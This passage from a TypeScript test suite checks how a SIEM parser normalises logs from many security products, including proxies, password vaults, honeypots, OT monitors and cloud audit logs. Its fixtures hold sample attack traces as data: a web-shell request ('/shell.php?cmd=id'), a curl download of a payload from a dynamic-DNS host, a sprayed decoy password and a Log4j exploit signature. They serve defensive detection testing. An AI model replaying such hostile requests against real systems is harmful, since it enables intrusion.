  // parsers required the flat spellings, so the documented shape was declined.
  const vec: any = parseLogLine(JSON.stringify({ id: 4412,
    detection_type: "External Remote Access", detection_category: "COMMAND & CONTROL",
    threat: 88, certainty: 92,
    src_host: { id: 1, ip: "10.4.9.22", name: "WKS-22" },
    dst_ips: ["203.0.113.66"], state: "active", triaged: false,
    summary: { dst_ips: ["203.0.113.66"], num_sessions: 12 } }));
  ok(/vectra/i.test(String(vec?.source ?? "")) && vec?.level === "error",
    `3ck: threat 88 / certainty 92 is not informational (got ${vec?.parserUsed}/${vec?.level})`);
  ok(vec?.sourceIp === "10.4.9.22" && vec?.destinationIp === "203.0.113.66"
     && vec?.hostname === "WKS-22",
    `3ck: both endpoints and the host (got ${vec?.sourceIp} → ${vec?.destinationIp})`);
  ok(vec?.fields?.threatScore === 88 && vec?.fields?.certaintyScore === 92,
    `3ck: Vectra's own two scores are columns (got ${JSON.stringify(vec?.fields)})`);

  // ProxySG printed the authenticated proxy user into the MESSAGE and never put
  // it in the user column — the field every threshold and UEBA rule keys on.
  const bc: any = parseLogLine('2026-08-21 09:02:00 41 10.4.9.22 jrivera CORP\\Finance - DENIED "Malicious Sources" - 403 TCP_DENIED GET text/html https kj3x9nals.duckdns.org 443 /payload.exe - "curl/7.68.0" 203.0.113.66 512 0 -');
  ok(bc?.user === "jrivera" && bc?.action === "block",
    `3ck: the person who requested the blocked download (got ${bc?.user}/${bc?.action})`);
  // ELFF writes "-" for an unauthenticated request; that is not a username.
  const bcAnon: any = parseLogLine('2026-08-21 09:03:00 12 10.4.9.23 - - - OBSERVED "Business" - 200 TCP_HIT GET text/html http example.com 80 /index.html - "Mozilla/5.0" 93.184.216.34 512 0 -');
  ok(!bcAnon?.user,
    `3ck: ELFF's "-" is not a username (got ${bcAnon?.user})`);

  // OneLogin populates `event_type_name` on every record and it was not in the
  // action chain at all, so a record carrying it still fell through to the
  // opaque `event_24` — a numbered action matches no rule and reads as nothing.
  const ol: any = parseLogLine(JSON.stringify({ id: 4412, event_type_id: 24, account_id: 1,
    created_at: "2026-08-21T09:12:00Z", user_id: 991, user_name: "J Rivera",
    actor_user_id: 1, actor_user_name: "admin@acme.com", ipaddr: "203.0.113.51",
    notes: "Deactivated OTP Device", otp_device_name: "Google Authenticator",
    event_type_name: "user_deactivated_otp_device" }));
  ok(ol?.action === "user_deactivated_otp_device",
    `3ck: the event names itself (got ${ol?.action})`);
  ok(ol?.level === "warn",
    `3ck: removing an MFA device is the step before the account is used (got ${ol?.level})`);
  ok(ol?.user === "admin@acme.com" && ol?.fields?.targetUser === "J Rivera",
    `3ck: the admin who did it and the account it was done to are different principals (got ${ol?.user}/${ol?.fields?.targetUser})`);
  // An ordinary successful login is untouched by the new level rule.
  const olOk: any = parseLogLine(JSON.stringify({ id: 4413, event_type_id: 5,
    created_at: "2026-08-21T09:13:00Z", user_name: "J Rivera",
    actor_user_name: "jrivera@acme.com", ipaddr: "10.4.2.9",
    event_type_name: "user_logged_in" }));
  ok(olOk?.level === "info",
    `3ck: a successful login stays at info (got ${olOk?.level})`);
}

// ── 3cl. The two password vaults, and a tactic that stringified to nothing ──
// A password manager is the single account whose compromise yields every other
// account, and neither of the two most widely deployed ones had a parser: both
// streams reached the generic JSON handler, which found no user, no address and
// no outcome in either. The third fix is smaller and worse — a field that was
// populated, indexed and completely meaningless.
{
  // ── 1Password Events API ──
  // An MFA failure on the vault, from another country. `target_user.email` and
  // `client.ip_address` were both present and both dropped.
  const op: any = parseLogLine(JSON.stringify({ uuid: "AB12",
    timestamp: "2026-08-20T14:02:11Z", session_uuid: "S99", type: "mfa",
    category: "mfa_failed", country: "RU",
    target_user: { uuid: "U1", email: "dana@corp.example", name: "Dana" },
    client: { app_name: "1Password for Mac", app_version: "8.10",
      ip_address: "185.220.101.7", os_name: "macOS", platform_name: "Desktop" } }));
  ok(op?.parserUsed === "1password",
    `3cl: the Events API shape is 1Password's, not anonymous JSON (got ${op?.parserUsed})`);
  ok(op?.user === "dana@corp.example" && op?.sourceIp === "185.220.101.7",
    `3cl: the account and the address it was attempted from (got ${op?.user}/${op?.sourceIp})`);
  ok(op?.level === "error",
    `3cl: a failed second factor on the password vault is not informational (got ${op?.level})`);
  ok(op?.action === "block" && op?.fields?.outcome === "failure",
    `3cl: the attempt did not authenticate (got ${op?.action}/${op?.fields?.outcome})`);
  ok(op?.fields?.sourceCountry === "RU" && op?.fields?.sessionId === "S99",
    `3cl: country and session are columns, not prose (got ${JSON.stringify(op?.fields)})`);
  // The negative: a successful sign-in is the overwhelming majority of this
  // stream and must stay quiet, or the level carries no information at all.
  const opOk: any = parseLogLine(JSON.stringify({ uuid: "AB13",
    timestamp: "2026-08-20T14:05:00Z", type: "credentials_ok", category: "success",
    country: "US", target_user: { uuid: "U1", email: "dana@corp.example" },
    client: { app_name: "1Password for Mac", ip_address: "10.2.3.4", os_name: "macOS" } }));
  ok(opOk?.level === "info" && opOk?.action === "allow",
    `3cl: a successful sign-in stays at info (got ${opOk?.level}/${opOk?.action})`);
  // The gate needs both halves of its own pairing, or it claims foreign JSON.
  ok(parseLogLine(JSON.stringify({ category: "success", message: "unrelated" }))?.parserUsed
       !== "1password",
    `3cl: a bare "category" is not a 1Password event`);

  // ── LastPass Enterprise reporting API ──
  // A stored credential leaving a shared collection — the record that says a
  // secret moved — arrived as anonymous JSON with no user and no address.
  const lp: any = parseLogLine(JSON.stringify({ Time: "2026-08-20 09:14:02",
    Username: "admin@corp.example", IP_Address: "198.51.100.20",
    Action: "Removed item from Shared Folder", Data: "Shared-Finance/prod-db-root" }));
  ok(lp?.parserUsed === "lastpass",
    `3cl: PascalCase-with-underscore columns are LastPass's (got ${lp?.parserUsed})`);
  ok(lp?.user === "admin@corp.example" && lp?.sourceIp === "198.51.100.20",
    `3cl: the admin who moved the secret, and from where (got ${lp?.user}/${lp?.sourceIp})`);
  ok(lp?.level === "warn",
    `3cl: a stored credential leaving a shared folder is not routine (got ${lp?.level})`);
  ok(lp?.fields?.targetObject === "Shared-Finance/prod-db-root",
    `3cl: which secret moved (got ${JSON.stringify(lp?.fields)})`);
  // The verdict column is for verdicts. An administrative verb copied into it
  // reads as an enforcement decision that never happened, and a free-text
  // sentence cannot be grouped — the operation belongs in its own field.
  ok(!lp?.action || /^(?:allow|block)$/.test(String(lp.action)),
    `3cl: "Removed item from Shared Folder" is not a verdict (got ${lp?.action})`);
  ok(lp?.fields?.operation === "Removed item from Shared Folder",
    `3cl: the verb is kept, in the column that is for verbs (got ${lp?.fields?.operation})`);
  // The negative: a routine login is not a shared-folder change.
  const lpOk: any = parseLogLine(JSON.stringify({ Time: "2026-08-20 09:00:00",
    Username: "bob@corp.example", IP_Address: "10.5.5.5", Action: "Login", Data: "" }));
  ok(lpOk?.level === "info" && lpOk?.category === "authentication",
    `3cl: a routine LastPass login stays at info (got ${lpOk?.level}/${lpOk?.category})`);

  // ── ExtraHop: mitre_tactics is an array of OBJECTS ──
  // `.join(",")` on `[{tactic_id:"TA0040"}]` produced the literal text
  // "[object Object]" — in the message and in the mitreTactic field. A
  // technique column that names no technique cannot be grouped or mapped, and
  // it is worse than an absent one because it looks populated.
  const eh: any = parseLogLine(JSON.stringify({ type: "ransomware_activity",
    title: "Suspicious File Renames Consistent with Ransomware", risk_score: 92,
    categories: ["sec.attack"], start_time: 1755697200000,
    mitre_tactics: [{ tactic_id: "TA0040", name: "Impact" }],
    participants: [{ role: "offender", hostname: "WKS-22", object_type: "ipaddr",
        object_value: "10.4.9.22" },
      { role: "victim", hostname: "fileserver-01", ipaddr: "10.4.2.30" }] }));
  ok(eh?.fields?.mitreTactic === "TA0040",
    `3cl: the tactic is the tactic id (got ${eh?.fields?.mitreTactic})`);
  ok(!/\[object Object\]/.test(String(eh?.message)),
    `3cl: the message names a tactic, not a stringified object (got ${eh?.message})`);
  ok(eh?.sourceIp === "10.4.9.22" && eh?.destinationIp === "10.4.2.30",
    `3cl: offender and victim addresses, spelled ipaddr and object_value (got ${eh?.sourceIp} → ${eh?.destinationIp})`);
  ok(eh?.timestamp instanceof Date && eh.timestamp.getUTCFullYear() === 2025,
    `3cl: start_time is milliseconds, not seconds (got ${eh?.timestamp?.toISOString?.()})`);
  // ExtraHop sits out of band. It detects; it permits and denies nothing.
  ok(!eh?.action,
    `3cl: an out-of-band NDR renders no verdict (got ${eh?.action})`);
}

// ── 3cm. Six honeypots that reported the opposite of what happened ──────────
// A honeypot is a DECOY. It accepts the connection, answers it, and records
// what the attacker does — that is the entire product. All six honeypot
// parsers hardcoded `action: "deny"`, which normalizes to `block`: an analyst
// filtering for what the perimeter stopped saw decoy hits and read them as
// defences holding, and an analyst hunting for successful intrusions filtered
// them out. Of every field a parser can get wrong, the verdict inverted is the
// one that argues against the reader.
{
  const decoys: [string, string, string][] = [
    ["opencanary-json", "opencanary-json", JSON.stringify({ dst_host: "10.0.0.9",
      dst_port: 445, logtype: 5000, node_id: "oc01", src_host: "203.0.113.44",
      utc_time: "2026-08-22T03:14:02Z",
      logdata: { USERNAME: "administrator", PASSWORD: "Summer2026!", DOMAIN: "CORP" } })],
    ["opencanary-syslog", "opencanary-syslog",
      `2026-08-22T03:14:02Z host opencanary: src_ip=203.0.113.44 dst_port=445 logtype=5000 node_id=oc01 logdata={"USERNAME":"administrator","PASSWORD":"Summer2026!","DOMAIN":"CORP"}`],
    ["tpot-json", "tpot-json", JSON.stringify({ type: "dionaea", src_ip: "198.51.100.77",
      dst_port: 445, proto: "tcp", country_code: "CN", sensor: "tpot01",
      "@timestamp": "2026-08-22T04:00:00Z", attacks: 9 })],
    ["tpot-syslog", "tpot-syslog",
      "2026-08-22T04:00:00Z host tpot: type=dionaea src_ip=198.51.100.77 dst_port=445 proto=tcp country_code=CN sensor=tpot01 attacks=9"],
    ["glastopf-json", "glastopf-json", JSON.stringify({ attack_type: "rfi",
      src: "192.0.2.30:54321", request: "GET /shell.php?cmd=id HTTP/1.1",
      sensor: "glast01", response: "200", timestamp: "2026-08-22T05:00:00Z" })],
    ["glastopf-syslog", "glastopf-syslog",
      `2026-08-22T05:00:00Z host glastopf: attack_type=rfi src=192.0.2.30:54321 request="GET /shell.php?cmd=id HTTP/1.1" sensor=glast01 response=200`],
  ];
  for (const [label, expectParser, line] of decoys) {
    const r: any = parseLogLine(line);
    ok(r?.parserUsed === expectParser,
      `3cm: ${label} still routes to its own parser (got ${r?.parserUsed})`);
    ok(!r?.action,
      `3cm: ${label} is a decoy — it accepted the connection and blocked nothing (got ${r?.action})`);
    ok(r?.sourceIp && r.sourceIp !== "-",
      `3cm: ${label} names who touched the decoy (got ${r?.sourceIp})`);
  }

  // OpenCanary: the syslog form never read `logdata`, so the account an
  // attacker tried against the decoy — the one field that makes a canary
  // record actionable, and the one its JSON sibling had all along — was
  // dropped. A credential attempt with no name cannot be matched to the real
  // account, or to the same attacker's attempts elsewhere.
  for (const [label, line] of [
    ["json", JSON.stringify({ dst_port: 445, logtype: 5000, node_id: "oc01",
      src_host: "203.0.113.44", utc_time: "2026-08-22T03:14:02Z",
      logdata: { USERNAME: "administrator", PASSWORD: "Summer2026!", DOMAIN: "CORP" } })],
    ["syslog", `2026-08-22T03:14:02Z host opencanary: src_ip=203.0.113.44 dst_port=445 logtype=5000 node_id=oc01 logdata={"USERNAME":"administrator","PASSWORD":"Summer2026!","DOMAIN":"CORP"}`],
  ] as [string, string][]) {
    const c: any = parseLogLine(line);
    ok(c?.user === "administrator",
      `3cm: OpenCanary ${label} names the account tried against the decoy (got ${c?.user})`);
    ok(c?.fields?.service === "SMB",
      `3cm: OpenCanary ${label} names the decoy service (got ${c?.fields?.service})`);
    ok(c?.fields?.credentialSupplied === "true",
      `3cm: OpenCanary ${label} records that a password was offered (got ${c?.fields?.credentialSupplied})`);
    // The password an attacker supplies to a decoy is very often a REAL
    // credential sprayed from elsewhere. That one was offered is the finding;
    // storing the value makes the SIEM a second place live credentials sit in
    // cleartext. It must not reach the message or a field.
    ok(!/Summer2026/.test(String(c?.message)) &&
       !/Summer2026/.test(JSON.stringify(c?.fields ?? {})),
      `3cm: OpenCanary ${label} does not store the supplied password (msg=${c?.message})`);
  }

  // T-Pot: `attacks` decides the level, and the JSON form left it out of the
  // message — the one number explaining why a record is `error` appeared
  // nowhere a reader could see it, and nowhere a rule could read it.
  const tp: any = parseLogLine(JSON.stringify({ type: "dionaea", src_ip: "198.51.100.77",
    dst_port: 445, proto: "tcp", country_code: "CN", sensor: "tpot01",
    "@timestamp": "2026-08-22T04:00:00Z", attacks: 9 }));
  ok(tp?.fields?.attackCount === 9 && /attacks=9/.test(String(tp?.message)),
    `3cm: T-Pot carries the count that set its level (got ${tp?.fields?.attackCount}/${tp?.message})`);
  ok(tp?.fields?.sourceCountry === "CN" && tp?.fields?.honeypotType === "dionaea",
    `3cm: T-Pot's country and decoy type are columns (got ${JSON.stringify(tp?.fields)})`);
  // A quiet single touch is not the same as nine, and the level must still say so.
  const tpQuiet: any = parseLogLine(JSON.stringify({ type: "dionaea", src_ip: "198.51.100.78",
    dst_port: 445, sensor: "tpot01", "@timestamp": "2026-08-22T04:01:00Z", attacks: 1 }));
  ok(tpQuiet?.level === "warn",
    `3cm: a single decoy touch stays below error (got ${tpQuiet?.level})`);

  // Glastopf: `response` is the status the decoy RETURNED — the proof it
  // served the attack rather than refusing it, which is exactly what the
  // hardcoded `deny` denied. The syslog form never read it at all.
  for (const [label, line] of [
    ["json", JSON.stringify({ attack_type: "rfi", src: "192.0.2.30:54321",
      request: "GET /shell.php?cmd=id HTTP/1.1", sensor: "glast01", response: "200",
      timestamp: "2026-08-22T05:00:00Z" })],
    ["syslog", `2026-08-22T05:00:00Z host glastopf: attack_type=rfi src=192.0.2.30:54321 request="GET /shell.php?cmd=id HTTP/1.1" sensor=glast01 response=200`],
  ] as [string, string][]) {
    const g: any = parseLogLine(line);
    ok(g?.fields?.httpStatus === "200",
      `3cm: Glastopf ${label} records the status the decoy returned (got ${g?.fields?.httpStatus})`);
    ok(g?.fields?.attackType === "rfi",
      `3cm: Glastopf ${label} keys the attack class (got ${g?.fields?.attackType})`);
  }
}

// ── 3cn. Detectors crediting themselves with a block, and a score never read ─
// Continuing the sweep 3cm started. Every product here observes and reports:
// GuardDuty reads CloudTrail, VPC flow and DNS logs and has no data path;
// Claroty and Dragos sit on a span port precisely because an ICS network
// cannot tolerate an inline device; IronDefense analyses a tap; Lookout
// classifies an app. None of them can stop anything, and all four asserted
// that they had.
{
  // AWS GuardDuty — an SSH brute force it only watched, reported as stopped.
  const gd: any = parseLogLine(
    `2026-08-22T06:00:00Z host guardduty: severity=8 type=UnauthorizedAccess:EC2/SSHBruteForce accountId=123456789012 region=us-east-1 resourceType=Instance instanceId=i-0abc123 title="SSH brute force" count=42`);
  ok(gd?.parserUsed === "guardduty-syslog",
    `3cn: the GuardDuty finding still routes to its own parser (got ${gd?.parserUsed})`);
  ok(!gd?.action,
    `3cn: GuardDuty detects and has no data path — it blocks nothing (got ${gd?.action})`);
  ok(gd?.level === "error",
    `3cn: severity 8 is not routine (got ${gd?.level})`);
  ok(gd?.fields?.findingCount === 42,
    `3cn: one failed SSH login and forty-two are not the same finding (got ${gd?.fields?.findingCount})`);
  ok(/SSH brute force/.test(String(gd?.message)),
    `3cn: the finding's own title reaches the message (got ${gd?.message})`);
  ok(gd?.fields?.findingType === "UnauthorizedAccess:EC2/SSHBruteForce"
     && gd?.fields?.accountId === "123456789012" && gd?.fields?.cloudRegion === "us-east-1",
    `3cn: finding type, account and region are columns (got ${JSON.stringify(gd?.fields)})`);

  // Claroty — a passive OT monitor reporting an unauthorized write to a PLC.
  const cl: any = parseLogLine(
    `2026-08-22T06:10:00Z host claroty: alert_type=UnauthorizedWrite severity=high src_ip=10.20.1.5 dst_ip=10.20.9.9 protocol=modbus site=Plant1 asset=PLC-3 description="Write to holding register"`);
  ok(cl?.parserUsed === "ot-security-syslog",
    `3cn: the Claroty record routes to the OT parser (got ${cl?.parserUsed})`);
  ok(!cl?.action,
    `3cn: a span-port OT monitor observes the write, it does not prevent it (got ${cl?.action})`);
  // The addresses were never read at all — which station wrote to which
  // controller is the entire finding on a plant floor.
  ok(cl?.sourceIp === "10.20.1.5" && cl?.destinationIp === "10.20.9.9",
    `3cn: both ends of the OT write (got ${cl?.sourceIp} → ${cl?.destinationIp})`);
  ok(cl?.fields?.otProtocol === "modbus" && cl?.fields?.targetObject === "PLC-3",
    `3cn: the controller and the protocol are columns (got ${JSON.stringify(cl?.fields)})`);
  ok(/Write to holding register/.test(String(cl?.message)),
    `3cn: the vendor's own description survives (got ${cl?.message})`);

  // Dragos names its records `detection_id` and classes them by `quad` —
  // neither word was in the parser's second gate, so a CRITICAL OT detection
  // matched the vendor test, failed that one, and fell through to the generic
  // key=value parser, which filed it as info/general.
  const dg: any = parseLogLine(
    `2026-08-22T06:11:00Z host dragos: detection_id=DRG-991 severity=critical src_ip=10.20.1.6 dst_ip=10.20.9.10 protocol=dnp3 asset=RTU-2 quad=CONFIGURATION`);
  ok(dg?.parserUsed === "ot-security-syslog",
    `3cn: a Dragos detection reaches the OT parser, not the generic one (got ${dg?.parserUsed})`);
  // Spelled the house way: parseLogLine folds separators and case into the
  // form _houseCategory has always produced, and gate 3ek holds that no
  // unfolded spelling can reach the column at all.
  ok(dg?.level === "error" && dg?.category === "ot_security",
    `3cn: a critical OT detection is not info/general (got ${dg?.level}/${dg?.category})`);
  ok(dg?.fields?.detectionId === "DRG-991" && dg?.fields?.otProtocol === "dnp3",
    `3cn: the detection id and protocol are columns (got ${JSON.stringify(dg?.fields)})`);

  // IronNet IronDefense — the ladder only ever matched the WORDS
  // critical/high/medium, and IronDefense scores numerically, so `severity=90`
  // matched nothing and rendered `info`, below every alerting threshold.
  const irn: any = parseLogLine(
    "2026-08-22T06:20:00Z host ironnet: alert_id=IN-5521 severity=90 src_ip=192.0.2.55 dst_ip=10.1.1.9 analytic=BeaconDetection confidence=0.93");
  ok(irn?.parserUsed === "ironnet",
    `3cn: the IronNet alert routes to its own parser (got ${irn?.parserUsed})`);
  ok(irn?.level === "error",
    `3cn: a numeric severity of 90 is not informational (got ${irn?.level})`);
  ok(!irn?.action,
    `3cn: IronDefense analyses a tap — it renders no verdict (got ${irn?.action})`);
  ok(irn?.fields?.alertType === "BeaconDetection" && /BeaconDetection/.test(String(irn?.message)),
    `3cn: the analytic that fired is named, not "alert" (got ${irn?.message})`);
  ok(irn?.fields?.confidence === "0.93",
    `3cn: IronDefense's own confidence is a column (got ${irn?.fields?.confidence})`);
  // A scale this parser does not recognise must still never come out
  // informational — an NDR alert is by construction not routine.
  const irnLow: any = parseLogLine(
    "2026-08-22T06:21:00Z host ironnet: alert_id=IN-5522 severity=12 src_ip=192.0.2.56 dst_ip=10.1.1.9 analytic=DomainGeneration");
  ok(irnLow?.level === "warn",
    `3cn: an unrecognised numeric band floors at warn, never info (got ${irnLow?.level})`);
  // The word ladder it always had must keep working.
  const irnWord: any = parseLogLine(
    "2026-08-22T06:22:00Z host ironnet: alert_name=Exfil severity=critical src_ip=192.0.2.57 dst_ip=10.1.1.9");
  ok(irnWord?.level === "error",
    `3cn: the word ladder still reads critical (got ${irnWord?.level})`);

  // Lookout — a malicious app that was FOUND, reported as stopped. It is still
  // installed and still running; containment is a separate MDM action.
  const lk: any = parseLogLine(JSON.stringify({ deviceId: "dev-77",
    deviceFriendlyName: "sam-iphone", platform: "iOS", userEmail: "sam@corp.example",
    detectedAt: "2026-08-22T06:30:00Z",
    threat: { name: "Pegasus", severity: "Critical", type: "MALWARE" } }));
  ok(lk?.parserUsed === "lookout",
    `3cn: the Lookout alert routes to its own parser (got ${lk?.parserUsed})`);
  ok(!lk?.action,
    `3cn: Lookout classifies the app, it does not remove it (got ${lk?.action})`);
  ok(lk?.user === "sam@corp.example" && lk?.level === "error",
    `3cn: whose device, and a critical mobile threat is not warn (got ${lk?.user}/${lk?.level})`);
  ok(lk?.fields?.threatName === "Pegasus" && lk?.fields?.threatType === "MALWARE",
    `3cn: the threat is a column, not only prose (got ${JSON.stringify(lk?.fields)})`);
}

// ── 3co. Records that do not name their own product, and words that are not ──
//        verdicts
{
  // A PostgreSQL csvlog ROW DOES NOT NAME ITS PRODUCT. Its format is a column
  // layout; the string "postgres" appears only when the database user or the
  // database happens to be called that, or `application_name` is `psql`. The
  // dispatch pre-filter demanded that word, so ordinary traffic — an `app_rw`
  // user on `acmedb` with no application_name — never reached the parser and a
  // FATAL 28P01 password failure fell to `raw`: no user, no database, no
  // SQLSTATE, nothing for a brute-force rule to count. A client that sets no
  // application_name is exactly what a credential-stuffing tool looks like,
  // and the single fixture guarding this used the `postgres` superuser AND
  // `psql`, so it passed throughout. The tidiest possible record hid it.
  const pgReal: any = parseLogLine(
    '2026-08-23 10:23:44.555 UTC,"app_rw","acmedb",44231,"10.4.9.5:52344",68a1b2c3.acd7,3,'
    + '"authentication",2026-08-23 10:23:44 UTC,5/12,0,FATAL,28P01,'
    + '"password authentication failed for user ""app_rw""",,,,,,,,,"","client backend",,0');
  ok(pgReal?.parserUsed === "postgresql-csvlog",
    `3co: a csvlog row that never says "postgres" is still a csvlog row (got ${pgReal?.parserUsed})`);
  ok(pgReal?.user === "app_rw" && pgReal?.sourceIp === "10.4.9.5",
    `3co: the sprayed principal and the client address (got ${pgReal?.user}/${pgReal?.sourceIp})`);
  ok(pgReal?.level === "error" && pgReal?.category === "authentication",
    `3co: FATAL 28P01 is an authentication failure (got ${pgReal?.level}/${pgReal?.category})`);
  ok(/28P01/.test(String(pgReal?.message)),
    `3co: the SQLSTATE a brute-force rule counts (got ${pgReal?.message})`);
  // And the shape test must not start claiming arbitrary CSV.
  ok(parseLogLine('2026-08-23 10:23:44.555 UTC,alpha,beta,gamma,delta,epsilon,zeta,eta,theta,iota,kappa,lambda,mu')
       ?.parserUsed !== "postgresql-csvlog",
    `3co: an unquoted CSV line with no PostgreSQL severity is not claimed`);

  // Cisco says "fail" about hardware as readily as about people.
  // `%ETHPORT-5-IF_DOWN_LINK_FAILURE` and `%PLATFORM-2-FANMOD_FAN_FAILED` both
  // landed on `action="failed"` — the same verdict column an analyst counts to
  // find rejected credentials, so every flapping optic and dead PSU became an
  // authentication failure in the totals.
  for (const [label, line] of [
    ["link down", "<190>2026 Aug 23 10:21:00 sw-core-01 %ETHPORT-5-IF_DOWN_LINK_FAILURE: Interface Ethernet1/12 is down (Link failure)"],
    ["fan module", "<187>2026 Aug 23 10:21:30 sw-core-01 %PLATFORM-2-FANMOD_FAN_FAILED: Fan module 2 failed"],
  ] as [string, string][]) {
    const hw: any = parseLogLine(line);
    ok(!hw?.action,
      `3co: a ${label} failure is not a verdict about a principal (got ${hw?.action})`);
  }
  // Every authentication failure the branch used to catch must still be caught.
  for (const [label, line, wantUser] of [
    ["IOS login", "<189>2026 Aug 23 10:20:11 UTC: %SEC_LOGIN-4-LOGIN_FAILED: Login failed [user: admin] [Source: 198.51.100.23] [localport: 22] [Reason: Login Authentication Failed]", "admin"],
    ["ASA 611102", "<166>Aug 23 2026 10:30:00 fw-01 : %ASA-6-611102: User authentication failed: IP address: 203.0.113.5, Uname: jdoe", "jdoe"],
  ] as [string, string, string][]) {
    const af: any = parseLogLine(line);
    // SEC_LOGIN names the outcome in its mnemonic, so the IOS line says the
    // specific thing — a failed LOGIN — which is what the brute-force rules count.
    ok(af?.action === "fail" || af?.action === "failed" || af?.action === "login_failed",
      `3co: a ${label} failure still renders a verdict (got ${af?.action})`);
    ok(af?.user === wantUser && af?.category === "authentication",
      `3co: ${label} keeps the principal (got ${af?.user}/${af?.category})`);
  }

  // GCP: an OPERATION is not a verdict. `action` fell back to methodName when
  // GCP stated no verdict, so grouping by action returned thousands of method
  // names instead of allow/deny — and a DENIED IAM change read the same as one
  // that succeeded. The resource, the object of the action, was dropped whole.
  const gcp: any = parseLogLine(JSON.stringify({ protoPayload: {
      "@type": "type.googleapis.com/google.cloud.audit.AuditLog",
      authenticationInfo: { principalEmail: "deployer@acme.iam.gserviceaccount.com" },
      requestMetadata: { callerIp: "203.0.113.77" },
      serviceName: "storage.googleapis.com", methodName: "storage.buckets.setIamPolicy",
      resourceName: "projects/_/buckets/acme-prod-backups",
      authorizationInfo: [{ permission: "storage.buckets.setIamPolicy", granted: true }] },
    resource: { type: "gcs_bucket", labels: { project_id: "acme-prod" } },
    timestamp: "2026-08-23T10:15:00Z", severity: "NOTICE",
    logName: "projects/acme-prod/logs/cloudaudit.googleapis.com%2Factivity" }));
  ok(gcp?.parserUsed === "gcp",
    `3co: the audit record routes to the GCP parser (got ${gcp?.parserUsed})`);
  ok(!gcp?.action || /^(?:allow|block)$/.test(String(gcp.action)),
    `3co: a method name is not a verdict (got ${gcp?.action})`);
  ok(gcp?.fields?.operation === "storage.buckets.setIamPolicy",
    `3co: the operation is a typed column, more pivotable than free text (got ${gcp?.fields?.operation})`);
  ok(gcp?.fields?.targetObject === "projects/_/buckets/acme-prod-backups",
    `3co: an IAM policy was rewritten — on WHAT (got ${gcp?.fields?.targetObject})`);
  // `cloud_service`, not `cloudService`. This used to pin the latter, which is
  // in the field's ALIASES — resolved on the query side, not by the ingest
  // pick — so the value this assertion was checking reached
  // `labels.cloudService` and never `cloud.service.name`. The spelling in the
  // ingest list is the one that lands, and once the cloud backfill began
  // writing it, keeping both made one concept two `fields.*` keys, which
  // invariant 3el forbids. See tests/a-cloud-record-names-its-tenant.test.ts
  // section 8, which checks the column rather than the key.
  ok(gcp?.fields?.outcome === "success" && gcp?.fields?.cloud_service === "storage.googleapis.com",
    `3co: GCP's own authorization result and service (got ${JSON.stringify(gcp?.fields)})`);
  ok(gcp?.user === "deployer@acme.iam.gserviceaccount.com",
    `3co: the service account that did it (got ${gcp?.user})`);
  // The two GCP log types that DO state a verdict must still state it.
  const armor: any = parseLogLine(JSON.stringify({
    httpRequest: { requestMethod: "GET", requestUrl: "https://shop.acme.com/?id=1", status: 403,
      remoteIp: "203.0.113.200" },
    jsonPayload: { enforcedSecurityPolicy: { name: "acme-waf", outcome: "DENY", priority: 1000 } },
    resource: { type: "http_load_balancer", labels: { project_id: "acme-prod" } },
    timestamp: "2026-08-23T10:40:00Z", severity: "WARNING",
    logName: "projects/acme-prod/logs/requests" }));
  ok(armor?.action === "block",
    `3co: a Cloud Armor DENY still renders its real verdict (got ${armor?.action})`);
  const fw: any = parseLogLine(JSON.stringify({
    jsonPayload: { connection: { src_ip: "203.0.113.9", src_port: 51515, dest_ip: "10.128.0.4",
      dest_port: 22, protocol: 6 }, disposition: "DENIED",
      rule_details: { reference: "network:default/firewall:deny-ssh" } },
    resource: { type: "gce_subnetwork", labels: { project_id: "acme-prod" } },
    timestamp: "2026-08-23T10:41:00Z",
    logName: "projects/acme-prod/logs/compute.googleapis.com%2Ffirewall" }));
  ok(fw?.action === "block" && fw?.sourceIp === "203.0.113.9",
    `3co: a firewall DENIED still renders its real verdict (got ${fw?.action}/${fw?.sourceIp})`);
}

// ── 3cp. A second syslog form, a generic parser that won by ordering ────────
{
  // Firepower emits intrusion events in a BRACKETED Snort form as well as the
  // key-value one, and none of it was read: no source, no destination, no
  // port, no signature id, no severity. A network trojan against SMB at
  // Priority 1 arrived at `info`, below every threshold. `[Classification: A
  // Network Trojan was Detected]` was captured by a pattern that stopped at
  // the first space, so the category column read "A"; and the policy capture
  // had no right-hand boundary, so it swallowed the rest of the line and filed
  // the whole alert as a policy name.
  const fmcB: any = parseLogLine(
    "<113>2026 Aug 24 09:00:00 fmc01 SFIMS: [Primary Detection Engine (a1b2)] [Rule: 1:2019401:5] "
    + "[Impact: 2] [Classification: A Network Trojan was Detected] [Priority: 1] {TCP} "
    + "203.0.113.55:44321 -> 10.4.2.30:445 (snort_match)");
  ok(fmcB?.parserUsed === "fmc",
    `3cp: the bracketed Snort form is still an FMC record (got ${fmcB?.parserUsed})`);
  ok(fmcB?.sourceIp === "203.0.113.55" && fmcB?.destinationIp === "10.4.2.30" && fmcB?.port === 445,
    `3cp: the tuple the alert is about (got ${fmcB?.sourceIp} → ${fmcB?.destinationIp}:${fmcB?.port})`);
  ok(fmcB?.level === "error",
    `3cp: a Priority 1 / Impact 2 network trojan is not informational (got ${fmcB?.level})`);
  ok(fmcB?.fields?.category === "A Network Trojan was Detected",
    `3cp: the classification is a sentence, not its first letter (got ${fmcB?.fields?.category})`);
  ok(fmcB?.fields?.signatureId === "1:2019401",
    `3cp: [Rule: gid:sid:rev] is the signature id (got ${fmcB?.fields?.signatureId})`);
  ok(fmcB?.fields?.impact === 2 && fmcB?.fields?.vendorSeverity === "1",
    `3cp: Firepower's own two severity statements (got ${JSON.stringify(fmcB?.fields)})`);
  // A signature id is not a policy name, and the capture must not run on.
  ok(!fmcB?.fields?.policyName,
    `3cp: the rule id is not filed as a policy (got ${fmcB?.fields?.policyName})`);
  ok(!/Impact: 2/.test(String(fmcB?.fields?.policyName ?? "")),
    `3cp: no capture swallows the rest of the line`);
  ok(/Network Trojan/.test(String(fmcB?.message)),
    `3cp: the record says what was detected (got ${fmcB?.message})`);
  // Both forms that already worked must keep working — this added a form.
  const fmcKv: any = parseLogLine("FMC: Priority=1 EventType=IntrusionEvent Classification=attempted-admin "
    + "SrcIP=203.0.113.45 DstIP=10.20.4.17 SrcPort=51844 DstPort=443 Protocol=tcp Action=Blocked "
    + "GID=1 SID=58722 Message=SERVER-WEBAPP Log4j JNDI remote code execution attempt");
  ok(/Log4j JNDI remote code execution attempt/.test(String(fmcKv?.message))
     && fmcKv?.fields?.category === "attempted-admin",
    `3cp: the key-value form still reads its signature and classification (got ${fmcKv?.message})`);
